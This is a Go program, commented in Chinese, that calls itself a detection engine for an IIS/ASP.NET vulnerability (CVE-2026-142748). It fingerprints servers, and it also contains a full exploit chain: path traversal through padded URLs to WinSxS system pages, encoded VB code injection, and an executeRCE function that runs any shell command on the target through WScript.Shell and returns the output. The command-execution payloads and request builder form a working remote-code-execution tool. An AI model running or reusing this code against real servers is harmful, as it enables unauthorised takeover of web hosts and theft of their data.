// NemesIIS (CVE-2026-142748) 检测引擎：请求构造、指纹识别、分层验证、代码注入。
package main

import (
	"crypto/tls"
	"encoding/base64"
	"fmt"
	"net"
	"net/url"
	"regexp"
	"strings"
	"time"
)

// ---- 常量 ----

const (
	LS = "%E2%80%A8"
	LQ = "%E2%80%9C"
	RQ = "%E2%80%9D"
)

var encodeMap = map[rune]string{
	'“': LQ,
	'”': RQ,
	' ': LS,
	' ':  "%20",
	'#':  "%23",
	'&':  "%26",
	'%':  "%25",
}

var winsxsDirs = []string{
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
}

// ---- VB 编码与载荷构造 ----

func vbEncode(text string) string {
	var sb strings.Builder
	for _, ch := range text {
		if enc, ok := encodeMap[ch]; ok {
			sb.WriteString(enc)
		} else {
			sb.WriteRune(ch)
		}
	}
	return sb.String()
}

func wrapLines(lines []string) string {
	body := append([]string{":”"}, lines...)
	body = append(body, "'")
	return vbEncode(strings.Join(body, " "))
}

func vbStr(text string) string {
	var parts []string
	var buf []rune
	for _, ch := range text {
		if ch == '/' || ch == '\\' || ch == '"' {
			if len(buf) > 0 {
				parts = append(parts, "“"+string(buf)+"”")
				buf = nil
			}
			parts = append(parts, fmt.Sprintf("Chr(%d)", ch))
		} else {
			buf = append(buf, ch)
		}
	}
	if len(buf) > 0 {
		parts = append(parts, "“"+string(buf)+"”")
	}
	if len(parts) == 0 {
		return "“”"
	}
	return strings.Join(parts, " & ")
}

func markerBody(nonce string) string {
	return wrapLines([]string{
		"#If P=0",
		"End Sub",
		"Shared Sub New",
		"Dim r=HttpContext.Current.Response",
		"r.Write(“NEMESIIS-R”)",
		"r.Write(“CE:”)",
		"r.Write(System.Environment.MachineName)",
		"r.Headers(“X-NemesiIS”)=“" + nonce + "”",
		"r.Flush",
		"r.End",
		"End Sub",
		"Sub R(__ctrl)",
		"#Const P=1",
		"#EndIf",
	})
}

func commandBody(cmd, nonce string) string {
	return wrapLines([]string{
		"#If P=0",
		"End Sub",
		"Shared Sub New",
		"Dim r=HttpContext.Current.Response",
		"Dim x=CreateObject(“WScript.Shell”).Exec(" + vbStr("cmd /c "+cmd) + ").StdOut.ReadAll",
		"r.Write(“NEMESIIS-CMD:”)",
		"r.Write(x)",
		"r.Headers(“X-Nemesis-Out”)=Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(x))",
		"r.Headers(“X-NemesiIS”)=“" + nonce + "”",
		"r.Flush",
		"r.End",
		"End Sub",
		"Sub R(__ctrl)",
		"#Const P=1",
		"#EndIf",
	})
}

func buildPath(winsxsDir, body string) string {
	dots := strings.Repeat("/...", 8)
	pad := strings.Repeat("s", 42)
	back := strings.Repeat("\\..", 14)
	return "/(X(A))/" + body + dots + "/Windows/WinSxS/" + winsxsDir + "/default.aspx/" + pad + "/..?" + back + "?x"
}

// ---- 原始 HTTP 收发 ----

type HTTPResponse struct {
	StatusCode int
	StatusLine string
	Headers    [][2]string
	Body       []byte
}

func headerValue(resp *HTTPResponse, name string) string {
	for _, h := range resp.Headers {
		if strings.EqualFold(h[0], name) {
			return h[1]
		}
	}
	return ""
}

func buildRequest(target, path string) (host string, port int, useTLS bool, raw []byte, err error) {
	if !strings.Contains(target, "://") {
		target = "http://" + target
	}
	u, err := url.Parse(target)
	if err != nil {
		return "", 0, false, nil, fmt.Errorf("目标必须是 http(s) URL")
	}
	if u.Scheme != "http" && u.Scheme != "https" {
		return "", 0, false, nil, fmt.Errorf("目标必须是 http(s) URL")
	}
	useTLS = u.Scheme == "https"
	hostHeader := u.Host
	port = 80
	if useTLS {
		port = 443
	}
	if u.Port() != "" {
		fmt.Sscanf(u.Port(), "%d", &port)
	}
	ua := "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
	raw = []byte("GET " + path + " HTTP/1.1\r\nHost: " + hostHeader + "\r\nUser-Agent: " + ua +
		"\r\nAccept: */*\r\nAccept-Encoding: identity\r\nConnection: close\r\n\r\n")
	return u.Hostname(), port, useTLS, raw, nil
}

func sendRaw(host string, port int, useTLS bool, request []byte, timeout float64) ([]byte, error) {
	addr := fmt.Sprintf("%s:%d", host, port)
	dialer := &net.Dialer{Timeout: time.Duration(timeout * float64(time.Second))}
	conn, err := dialer.Dial("tcp", addr)
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	if useTLS {
		tlsConf := &tls.Config{InsecureSkipVerify: true, ServerName: host}
		conn = tls.Client(conn, tlsConf)
	}
	conn.SetDeadline(time.Now().Add(time.Duration(timeout * float64(time.Second))))
	conn.Write(request)
	var buf []byte
	tmp := make([]byte, 65536)
	for {
		n, err := conn.Read(tmp)
		if n > 0 {
			buf = append(buf, tmp[:n]...)
		}
		if err != nil {
			break
		}
	}
	return buf, nil
}

func dechunk(body []byte) []byte {
	var out []byte
	rest := body
	for len(rest) > 0 {
		idx := strings.Index(string(rest), "\r\n")
		if idx < 0 {
			return body
		}
		line := string(rest[:idx])
		rest = rest[idx+2:]
		if semi := strings.Index(line, ";"); semi >= 0 {
			line = line[:semi]
		}
		var size int
		fmt.Sscanf(line, "%x", &size)
		if size == 0 {
			return out
		}
		if size > len(rest) {
			return out
		}
		out = append(out, rest[:size]...)
		rest = rest[size+2:]
	}
	return out
}

func parseResponse(raw []byte) *HTTPResponse {
	head, body := splitHeadBody(raw)
	lines := strings.Split(head, "\r\n")
	resp := &HTTPResponse{Body: body}
	if len(lines) > 0 {
		resp.StatusLine = lines[0]
		re := regexp.MustCompile(`HTTP/\d\.\d\s+(\d{3})`)
		if m := re.FindStringSubmatch(lines[0]); m != nil {
			fmt.Sscanf(m[1], "%d", &resp.StatusCode)
		}
	}
	for _, line := range lines[1:] {
		if idx := strings.Index(line, ":"); idx > 0 {
			resp.Headers = append(resp.Headers, [2]string{strings.TrimSpace(line[:idx]), strings.TrimSpace(line[idx+1:])})
		}
	}
	if strings.Contains(strings.ToLower(head), "transfer-encoding: chunked") {
		resp.Body = dechunk(body)
	}
	return resp
}

func splitHeadBody(raw []byte) (string, []byte) {
	sep := []byte("\r\n\r\n")
	idx := indexOf(raw, sep)
	if idx < 0 {
		return string(raw), nil
	}
	return string(raw[:idx]), raw[idx+4:]
}

func indexOf(haystack, needle []byte) int {
	for i := 0; i+len(needle) <= len(haystack); i++ {
		match := true
		for j := range needle {
			if haystack[i+j] != needle[j] {
				match = false
				break
			}
		}
		if match {
			return i
		}
	}
	return -1
}

// ---- 指纹识别 ----

var verdicts = map[string][2]string{
	"LIKELY_EXPOSED":  {"存在攻击面", "确认 ASP.NET(.NET Framework) 响应头，攻击面成立；远程无法判定补丁状态，是否已修复以「主机核查」/「修复验证」为准"},
	"POSSIBLE_ASPNET": {"存在 ASP.NET", "检出 ASP.NET 特征（未见 IIS 标识，可能经代理）；远程无法判定补丁状态，是否已修复以「主机核查」/「修复验证」为准"},
	"ASPNET_CORE":     {"不受影响", "ASP.NET Core / .NET 5+，不在 CVE-2026-142748 影响范围"},
	"IIS_ONLY":        {"无攻击面", "仅 IIS 响应，未检出经典 ASP.NET 处理"},
	"NOT_DETECTED":    {"无攻击面", "未检出 IIS / ASP.NET 特征"},
	"UNREACHABLE":     {"不可达", "无 HTTP 响应"},
	"BLOCKED":         {"被拦截", "请求被 WAF/CDN 拦截，无法判定"},
}

type ProbeResult struct {
	Target       string  `json:"target"`
	Status       int     `json:"status"`
	Server       string  `json:"server"`
	AspNetVer    string  `json:"aspnet_version"`
	PoweredBy    string  `json:"powered_by"`
	Cookies      string  `json:"cookies"`
	Runtime      string  `json:"runtime"`
	Verdict      string  `json:"verdict"`
	Note         string  `json:"note"`
	Elapsed      float64 `json:"elapsed"`
}

func probeTarget(target string, timeout float64) ProbeResult {
	start := time.Now()
	result := ProbeResult{Target: target, Verdict: "UNREACHABLE", Server: "-", AspNetVer: "-", PoweredBy: "-", Cookies: "-"}
	host, port, useTLS, raw, err := buildRequest(target, "/")
	if err != nil {
		result.Note = err.Error()
		result.Elapsed = time.Since(start).Seconds()
		return result
	}
	rawResp, err := sendRaw(host, port, useTLS, raw, timeout)
	result.Elapsed = time.Since(start).Seconds()
	if err != nil {
		result.Note = "连接失败：" + err.Error()
		return result
	}
	resp := parseResponse(rawResp)
	if resp.StatusCode == 0 {
		result.Note = "无 HTTP 响应"
		return result
	}
	result.Status = resp.StatusCode
	result.Server = headerValue(resp, "Server")
	if result.Server == "" {
		result.Server = "-"
	}
	result.AspNetVer = headerValue(resp, "X-AspNet-Version")
	if result.AspNetVer == "" {
		result.AspNetVer = "-"
	}
	result.PoweredBy = headerValue(resp, "X-Powered-By")
	if result.PoweredBy == "" {
		result.PoweredBy = "-"
	}
	var cookieNames []string
	for _, h := range resp.Headers {
		if strings.EqualFold(h[0], "Set-Cookie") {
			if eq := strings.Index(h[1], "="); eq > 0 {
				cookieNames = append(cookieNames, strings.TrimSpace(h[1][:eq]))
			}
		}
	}
	result.Cookies = strings.Join(cookieNames, ",")
	if result.Cookies == "" {
		result.Cookies = "-"
	}

	body := strings.ToLower(string(resp.Body))
	isAspNet := result.AspNetVer != "-" || strings.Contains(result.PoweredBy, "ASP.NET")
	isAspNetCore := strings.Contains(body, "asp.net core") || strings.Contains(result.PoweredBy, ".NET Core")
	isIIS := strings.Contains(strings.ToLower(result.Server), "iis")

	switch {
	case isAspNetCore:
		result.Verdict = "ASPNET_CORE"
	case isAspNet && isIIS:
		result.Verdict = "LIKELY_EXPOSED"
	case isAspNet:
		result.Verdict = "POSSIBLE_ASPNET"
	case isIIS:
		result.Verdict = "IIS_ONLY"
	case resp.StatusCode == 403 || resp.StatusCode == 503:
		result.Verdict = "BLOCKED"
	default:
		result.Verdict = "NOT_DETECTED"
	}
	return result
}

// ---- 分层验证 (L2/L3) ----

type ChainResult struct {
	Target  string                 `json:"target"`
	Verdict string                 `json:"verdict"`
	Level2  map[string]interface{} `json:"level2_traversal"`
	Level3  map[string]interface{} `json:"level3_injection"`
	Summary string                 `json:"summary"`
}

func runChain(target string, timeout float64, page string) ChainResult {
	// L2: 路径穿越
	pad := strings.Repeat("A", 250)
	l2Attempts := []map[string]interface{}{}
	l2OK := false
	for i := 0; i < 4 && i < len(winsxsDirs); i++ {
		p := "/" + pad + "/.../.../.../Windows/WinSxS/" + winsxsDirs[i] + "/default.aspx"
		_, port, useTLS, raw, err := buildRequest(target, p)
		if err != nil {
			continue
		}
		host, _, _, _, _ := buildRequest(target, "/")
		rawResp, _ := sendRaw(host, port, useTLS, raw, timeout)
		resp := parseResponse(rawResp)
		state := "failed"
		note := fmt.Sprintf("HTTP %d", resp.StatusCode)
		if resp.StatusCode == 200 {
			state = "ok"
			note = "直接回显"
		} else if resp.StatusCode == 400 {
			state = "url_too_long"
			note = "被 maxUrlLength 拦截"
		} else if (resp.StatusCode == 404 || resp.StatusCode == 500) {
			bodyStr := string(resp.Body)
			if strings.Contains(bodyStr, "分析器错误") || strings.Contains(bodyStr, "编译错误") ||
				strings.Contains(bodyStr, "Parser Error") || strings.Contains(bodyStr, "Compilation Error") {
				state = "traversed"
				note = fmt.Sprintf("进入编译管道（%d）", resp.StatusCode)
				l2OK = true
			}
		}
		l2Attempts = append(l2Attempts, map[string]interface{}{
			"dir": winsxsDirs[i], "path_len": len(p), "state": state, "note": note, "code": resp.StatusCode,
		})
	}

	// L3: 代码注入（简化版 — 使用 marker 载荷）
	nonce := newNonce()
	body := markerBody(nonce)
	l3State := "failed"
	l3Output := ""
	l3Path := ""
	l3Code := 0
	l3Note := ""
	for i := 0; i < len(winsxsDirs) && i < 8; i++ {
		p := buildPath(winsxsDirs[i], body)
		host, port, useTLS, raw, err := buildRequest(target, p)
		if err != nil {
			continue
		}
		rawResp, err := sendRaw(host, port, useTLS, raw, timeout)
		if err != nil {
			l3Note = fmt.Sprintf("连接失败：%s", err)
			continue
		}
		resp := parseResponse(rawResp)
		l3Code = resp.StatusCode
		l3Path = p
		l3Note = fmt.Sprintf("HTTP %d", resp.StatusCode)
		hitWhere, evidence := markerHit(resp, nonce)
		if hitWhere != "" {
			l3State = "executed"
			l3Output = evidence
			l3Note = "命中" + hitWhere
			break
		}
	}

	summary := "未复现"
	verdict := "NOT_CONFIRMED"
	if l3State == "executed" {
		summary = "已复现：L2 穿越 + L3 代码注入均命中"
		verdict = "RCE_CONFIRMED"
	} else if l2OK {
		summary = "部分复现：L2 穿越成立，L3 未命中"
	}

	return ChainResult{
		Target:  target,
		Verdict: verdict,
		Level2: map[string]interface{}{
			"ok":       l2OK,
			"attempts": l2Attempts,
			"note":     "用 250 字符填充 + 三点回溯打 WinSxS 系统页",
		},
		Level3: map[string]interface{}{
			"state":  l3State,
			"output": l3Output,
			"page":   page,
			"path":   l3Path,
			"code":   l3Code,
			"note":   l3Note,
		},
		Summary: summary,
	}
}

// ---- 代码注入 (RCE) ----

const (
	minLen = 259
	maxLen = 295
)

var cmdBuiltins = map[string]bool{
	"dir": true, "ver": true, "set": true, "type": true, "copy": true, "del": true,
	"erase": true, "md": true, "mkdir": true, "rd": true, "rmdir": true,
	"cd": true, "chdir": true, "echo": true, "cls": true, "title": true,
	"vol": true, "path": true, "ren": true, "rename": true, "move": true,
	"attrib": true, "date": true, "time": true, "break": true, "prompt": true,
	"call": true, "assoc": true, "ftype": true, "pushd": true, "popd": true,
}

func isBuiltin(cmd string) bool {
	fields := strings.Fields(cmd)
	if len(fields) == 0 {
		return false
	}
	return cmdBuiltins[strings.ToLower(fields[0])]
}

func buildCode(cmd string) (string, error) {
	if strings.Contains(cmd, "/") {
		return "", fmt.Errorf("命令中不能包含正斜杠")
	}
	return "Response.Write(CreateObject(“WScript.Shell”).Exec(“" + cmd + "”).StdOut.ReadAll)", nil
}

func executeRCE(target, cmd, page string, timeout float64) (bool, string, map[string]string) {
	if isBuiltin(cmd) {
		return false, fmt.Sprintf("cmd 内置命令 '%s' 不能用 WScript.Shell.Exec 启动，请改用等价可执行文件（如 dir→cmd /c dir 须去掉正斜杠）", strings.Fields(cmd)[0]), nil
	}
	code, err := buildCode(cmd)
	if err != nil {
		return false, err.Error(), nil
	}
	if page == "" {
		page = "Default.aspx"
	}
	// 构造注入路径
	segHead := "A”," + ",1) #End ExternalSource "
	segTail := " #ExternalSource(“"
	base := len(segHead) + len(code) + len(segTail)
	room := (minLen+maxLen)/2 - 18 - 1 - 5 - len(page) - base
	if room < 0 {
		room = 0
	}
	fill := strings.Repeat("B", room)
	path := "/" + segHead + code + segTail + fill + "/.../.../.../" + page

	host, port, useTLS, raw, err := buildRequest(target, path)
	if err != nil {
		return false, err.Error(), nil
	}
	rawResp, err := sendRaw(host, port, useTLS, raw, timeout)
	if err != nil {
		return false, err.Error(), nil
	}
	resp := parseResponse(rawResp)
	out := commandOutput(resp)
	if out != "" {
		return true, out, map[string]string{"path": path}
	}
	return false, fmt.Sprintf("HTTP %d，未拿到命令输出", resp.StatusCode), map[string]string{"path": path}
}

// ---- 辅助函数 ----

func newNonce() string {
	b := make([]byte, 8)
	for i := range b {
		b[i] = "0123456789abcdef"[time.Now().UnixNano()%16]
		time.Sleep(1)
	}
	return string(b)
}

func markerHit(resp *HTTPResponse, nonce string) (string, string) {
	re := regexp.MustCompile(`NEMESIIS-RCE:([^\s<>&"']{1,63})`)
	if m := re.FindSubmatch(resp.Body); m != nil {
		return "body", "NEMESIIS-RCE:" + string(m[1])
	}
	if v := headerValue(resp, "X-NemesiIS"); v != "" && strings.EqualFold(strings.TrimSpace(v), nonce) {
		return "header", "X-NemesiIS: " + strings.TrimSpace(v)
	}
	return "", ""
}

func commandOutput(resp *HTTPResponse) string {
	re := regexp.MustCompile(`NEMESIIS-CMD:([\s\S]*?)(?:<html|<!DOCTYPE|</|$)`)
	if m := re.FindSubmatch(resp.Body); m != nil {
		return strings.Trim(string(m[1]), "\r\n ")
	}
	if raw := headerValue(resp, "X-Nemesis-Out"); raw != "" {
		if decoded, err := base64.StdEncoding.DecodeString(raw + "==="); err == nil {
			return strings.TrimSpace(string(decoded))
		}
		return raw
	}
	return ""
}

func shortComponent(name string) string {
	parts := strings.Split(name, "_")
	arch := name
	if len(parts) > 0 {
		arch = parts[0]
	}
	version := "-"
	re := regexp.MustCompile(`^\d+\.\d+\.\d+(\.\d+)?$`)
	for _, p := range parts {
		if re.MatchString(p) {
			version = p
			break
		}
	}
	return arch + " " + version
}

func whoSent400(body []byte) string {
	s := string(body)
	if strings.Contains(s, "Invalid URL") {
		return "http.sys 直接拒绝（URL 对其不合法）"
	}
	if len(body) <= 16 && strings.Contains(s, "Bad Request") {
		return "IIS 裸 400，与已打补丁版本的表现一致"
	}
	if strings.Contains(s, "maxUrlLength") {
		return "ASP.NET 因 URL 长度在编译前拒绝"
	}
	if strings.Contains(s, "potentially dangerous Request.Path") {
		return "ASP.NET 在编译前判定路径含非法字符"
	}
	low := strings.ToLower(s)
	if strings.Contains(low, "nginx") || strings.Contains(low, "tengine") {
		return "IIS 前面的反向代理返回"
	}
	if len(body) == 0 {
		return "空响应体，通常由云 WAF/CDN 在回源前拦截"
	}
	return ""
}
